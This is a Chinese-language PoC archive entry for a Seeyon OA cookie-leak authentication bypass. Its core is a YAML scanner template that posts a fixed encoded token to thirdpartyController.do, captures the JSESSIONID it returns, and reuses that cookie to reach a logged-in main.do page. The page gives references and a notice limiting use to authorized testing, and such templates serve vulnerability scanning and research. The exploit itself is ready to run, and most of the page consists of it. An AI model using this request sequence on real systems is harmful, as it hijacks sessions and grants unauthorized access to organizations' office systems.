---
title: 'seeyon-oa-cookie-leak-login-bypass: Seeyon OA Cookie Leakage'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Seeyon OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/seeyon-oa-cookie-leak-login-bypass.yaml
biupoc_url: https://poc.biu.life/ti/sQKm9RNUXZbo8w0GjHY35DAPgG_UZjp0lJhsZApEOS2uJUxRzcAeBTvF3luVlaFoqb261YmD213yyvlyukZIEXB6m1jMAO9HpX8hf3g
references:
- https://github.com/chaitin/xray/blob/f90cf321bc4d294bbf6625a9c4853f3bfdf0a384/pocs/seeyon-oa-cookie-leak.yml
- https://www.vulncheck.com/advisories/seeyon-zhiyuan-oa-web-application-system-authentication-bypass
- https://nvd.nist.gov/view/vuln/detail?vulnId=CVE-2021-4461
- https://github.com/emadshanab/goby-poc/blob/main/Seeyon-OA-admin-cookie-leakage.json
- https://dbugs.ptsecurity.com/vulnerability/PT-2025-44459
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/seeyon/seeyon-oa-ucpcLogin-login-bypass.yaml
---

# seeyon-oa-cookie-leak-login-bypass: Seeyon OA Cookie Leakage

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sQKm9RNUXZbo8w0GjHY35DAPgG_UZjp0lJhsZApEOS2uJUxRzcAeBTvF3luVlaFoqb261YmD213yyvlyukZIEXB6m1jMAO9HpX8hf3g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seeyon OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="Seeyon-A8"

## PoC

```yaml
id: seeyon-oa-cookie-leak-login-bypass

info:
  name: Seeyon OA Cookie Leakage
  author: Print1n
  severity: critical
  verified: true
  description: |-
    app="Seeyon-A8"
  reference:
    - https://mp.weixin.qq.com/s/0AqdfTrZUVrwTMbKEKresg
  tags: seeyon,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: POST
      path: /seeyon/thirdpartyController.do
      body: method=access&enc=TT5uZnR0YmhmL21qb2wvZXBkL2dwbWVmcy9wcWZvJ04%2BLjgzODQxNDMxMjQzNDU4NTkyNzknVT4zNjk0NzI5NDo3MjU4
    expression: response.status == 200 && "JSESSIONID=(.*)".bmatches(response.raw_header)
    output:
      search: '"JSESSIONID=(?P<mycookie>.*?);".bsubmatch(response.raw_header)'
      mycookie: search["mycookie"]
  r1:
    request:
      method: GET
      path: /seeyon/main.do
      headers:
        Cookie: "JSESSIONID={{mycookie}}"
    expression: response.status == 200 && response.body.bcontains(b"<a href='/seeyon/main.do?method=logout'")
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_seeyon-oa-cookie-leak-login-bypass-seeyon-oa-cookie-leakage.yaml`](../../pocs/2025/2025_seeyon-oa-cookie-leak-login-bypass-seeyon-oa-cookie-leakage.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/seeyon-oa-cookie-leak-login-bypass.yaml
- https://github.com/chaitin/xray/blob/f90cf321bc4d294bbf6625a9c4853f3bfdf0a384/pocs/seeyon-oa-cookie-leak.yml
- https://www.vulncheck.com/advisories/seeyon-zhiyuan-oa-web-application-system-authentication-bypass
- https://nvd.nist.gov/view/vuln/detail?vulnId=CVE-2021-4461
- https://github.com/emadshanab/goby-poc/blob/main/Seeyon-OA-admin-cookie-leakage.json
- https://dbugs.ptsecurity.com/vulnerability/PT-2025-44459
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/seeyon/seeyon-oa-ucpcLogin-login-bypass.yaml
